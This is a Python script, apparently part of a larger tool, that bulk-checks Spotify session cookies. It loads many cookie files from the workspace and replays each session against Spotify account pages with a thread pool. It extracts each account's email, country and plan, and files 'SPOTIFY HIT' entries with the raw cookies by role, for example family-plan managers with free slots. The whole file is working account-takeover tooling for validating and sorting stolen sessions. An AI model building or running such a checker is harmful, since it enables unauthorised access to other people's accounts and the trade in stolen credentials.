#!/usr/bin/env python3
import os
import sys

_HERE = os.path.dirname(os.path.abspath(__file__))
if _HERE not in sys.path:
    sys.path.insert(0, _HERE)

from core import *  # noqa: F401,F403

# ---------------------------------------------------------------------------
# OPTION 1: CHECK COOKIES (check.py)
# ---------------------------------------------------------------------------
def check_single_account(account_idx: int, total_accounts: int, account_data: dict) -> dict:
    cookies = account_data["cookies"]
    raw_text = account_data["raw"]
    session = create_spotify_session(cookies)

    result = {
        "index": account_idx,
        "total": total_accounts,
        "status": "UNKNOWN",
        "source_file": account_data.get("source_file", "unknown"),
        "email": "Unknown",
        "country": "Unknown",
        "plan_name": "N/A",
        "role": "Unknown",
        "members_count": 0,
        "capacity": 6,
        "available_slots": 0,
        "raw": raw_text
    }

    em = re.search(r"Email:\s*([^\r\n]+)", raw_text)
    if em:
        result["email"] = em.group(1).strip()
    cm = re.search(r"Country:\s*([^\r\n]+)", raw_text)
    if cm:
        result["country"] = cm.group(1).strip()

    overview_url = "https://www.spotify.com/account/overview/"
    try:
        resp = session.get(overview_url, allow_redirects=True, timeout=10)
    except Exception as e:
        result["status"] = "ERROR"
        result["role"] = f"Request error: {e}"
        return result

    if "login" in resp.url or resp.status_code != 200:
        result["status"] = "EXPIRED"
        result["role"] = "Session expired"
        return result

    try:
        resp_prof = session.get("https://www.spotify.com/api/account-settings/v1/profile", timeout=6)
        if resp_prof.status_code == 200:
            pdata = resp_prof.json().get("profile", {})
            if pdata.get("email"):
                result["email"] = pdata.get("email")
            if pdata.get("country"):
                result["country"] = str(pdata.get("country")).upper()
    except Exception:
        pass

    plan_card = None
    shortcuts = []
    next_data = extract_next_data_from_html(resp.text)
    if next_data:
        try:
            pdata = next_data.get("props", {}).get("pageProps", {})
            widgets = pdata.get("dynamicWidgets", {})
            cards = widgets.get("PlanCard", [])
            shortcuts = widgets.get("Shortcut", [])
            if cards:
                plan_card = cards[0].get("props", {})
        except Exception:
            pass

    if not plan_card:
        result["status"] = "EXPIRED"
        result["role"] = "No subscription card found"
        return result

    result["plan_name"] = plan_card.get("planName", "Premium")
    desc = plan_card.get("description", "")
    sub_desc = plan_card.get("subDescription", "")
    facepile = plan_card.get("facePile", {})
    members = facepile.get("members", [])
    cap = facepile.get("maxCapacity", 6)

    result["members_count"] = len(members)
    result["capacity"] = cap
    result["available_slots"] = max(0, cap - len(members))

    plan_lower = result["plan_name"].lower()

    is_student    = any(k in plan_lower for k in STUDENT_KEYWORDS)
    is_family     = any(k in plan_lower for k in FAMILY_KEYWORDS)
    is_individual = any(k in plan_lower for k in INDIVIDUAL_KEYWORDS)

    if is_student:
        result["status"] = "STUDENT"
        result["role"]   = "Premium Student"
        return result

    if is_family:
        desc_lower    = desc.lower()
        has_member_kw = any(k in desc_lower for k in
                            ["member", "üye", "miembro", "membre", "mitglied"])

        if has_member_kw:
            is_mgr = False
        elif (
            "manager"          in desc_lower
            or "yöneticisisin" in desc_lower
            or "gestor"        in desc_lower
            or bool(sub_desc)
            or any("card"    in s.get("id", "").lower() or
                   "payment" in s.get("id", "").lower() for s in shortcuts)
            or any(k in desc_lower for k in
                   ["next bill", "bill is", "rechnung", "fatura", "cobro", "prochain"])
        ):
            is_mgr = True
        else:
            is_mgr = False

        if is_mgr:
            result["status"] = "MANAGER"
            result["role"]   = "Family Plan Manager (Admin)"
        else:
            result["status"] = "INVITED"
            result["role"]   = "Invited Family Member"

        return result

    if is_individual:
        result["status"] = "INDIVIDUAL"
        result["role"]   = result["plan_name"]
        return result

    result["status"] = "INDIVIDUAL"
    result["role"]   = result["plan_name"]
    return result


def save_account_check(res: dict):
    entry = (
        f"✅ SPOTIFY HIT\n"
        f"File: {res['source_file']}\n"
        f"Email: {res['email']}\n"
        f"Country: {res['country']}\n"
        f"Plan: {res['plan_name']}\n"
        f"Role: {res['role']}\n"
        f"{res['raw']}\n"
        f"========================================\n\n"
    )
    with file_lock:
        if res["status"] == "MANAGER":
            with open(MANAGER_FILE, "a", encoding="utf-8") as f:
                f.write(entry)
        elif res["status"] == "INVITED":
            with open(INVITED_FILE, "a", encoding="utf-8") as f:
                f.write(entry)
        elif res["status"] == "INDIVIDUAL":
            with open(INDIVIDUAL_FILE, "a", encoding="utf-8") as f:
                f.write(entry)
        elif res["status"] == "STUDENT":
            with open(STUDENT_FILE, "a", encoding="utf-8") as f:
                f.write(entry)
        else:
            with open(EXPIRED_FILE, "a", encoding="utf-8") as f:
                f.write(entry)



def run_check_cookies():
    clear_console()
    render_banner()
    print(center_line(f"{WHITE_BOLD}>>> RUNNING /check: CHECK COOKIES{RESET}") + "\n")

    cookie_files = find_cookie_files(SCRIPT_DIR)
    if not cookie_files:
        print(center_line(f"{RED_BRIGHT}[!] No cookie .txt files found across workspace.{RESET}"))
        wait_for_enter()
        return

    print(center_line(f"{GREEN_BRIGHT}[*] Found {len(cookie_files)} cookie file(s) across workspace.{RESET}"))

    accounts = []
    for fpath in cookie_files:
        try:
            file_accounts = parse_accounts_from_file(fpath)
            if file_accounts:
                rel_name = os.path.relpath(fpath, os.getcwd())
                for acc in file_accounts:
                    acc["source_file"] = rel_name
                accounts.extend(file_accounts)
        except Exception as e:
            print(center_line(f"{YELLOW_BR}[!] Skipping {os.path.basename(fpath)}: {e}{RESET}"))

    total = len(accounts)
    if total == 0:
        print(center_line(f"{RED_BRIGHT}[!] No valid cookie accounts found in any file.{RESET}"))
        wait_for_enter()
        return

    print(center_line(f"{GREEN_BRIGHT}[*] Loaded {total} total account(s) across {len(cookie_files)} file(s).{RESET}"))
    print(center_line(f"{GRAY}[*] Checking with {NUM_THREADS} threads...{RESET}") + "\n")

    counts = {"MANAGER": 0, "INVITED": 0, "INDIVIDUAL": 0, "STUDENT": 0, "EXPIRED": 0}

    with ThreadPoolExecutor(max_workers=NUM_THREADS) as executor:
        futures = [executor.submit(check_single_account, i, total, acc) for i, acc in enumerate(accounts, 1)]
        for fut in as_completed(futures):
            res = fut.result()
            save_account_check(res)
            st = res["status"]
            counts[st] = counts.get(st, 0) + 1

            with print_lock:
                print_card_box(
                    title=f"[{res['index']}/{total}] {res['email']}",
                    lines=[
                        ("Plan", res["plan_name"]),
                        ("Country", res["country"]),
                        ("Role", res["role"]),
                        ("Members", f"{res['members_count']} / {res['capacity']}"),
                        ("Free Slots", res["available_slots"]),
                    ],
                    status=st
                )

    print_summary_box(
        "CHECK COMPLETE SUMMARY",
        [
            f"  Total Checked : {WHITE_BOLD}{total:<12}{RESET}",
            f"  Managers      : {GREEN_BRIGHT}{counts.get('MANAGER', 0):<12}{RESET} (saved to results/manager.txt)",
            f"  Invited       : {CYAN_BRIGHT}{counts.get('INVITED', 0):<12}{RESET} (saved to results/invited.txt)",
            f"  Individual    : \033[38;2;147;112;219m{counts.get('INDIVIDUAL', 0):<12}{RESET} (saved to results/individual.txt)",
            f"  Student       : \033[38;2;255;140;0m{counts.get('STUDENT', 0):<12}{RESET} (saved to results/student.txt)",
            f"  Expired       : {RED_BRIGHT}{counts.get('EXPIRED', 0):<12}{RESET} (saved to results/expired.txt)",
        ],
        border_color=GREEN_BRIGHT,
    )
    wait_for_enter()



if __name__ == "__main__":
    run_check_cookies()
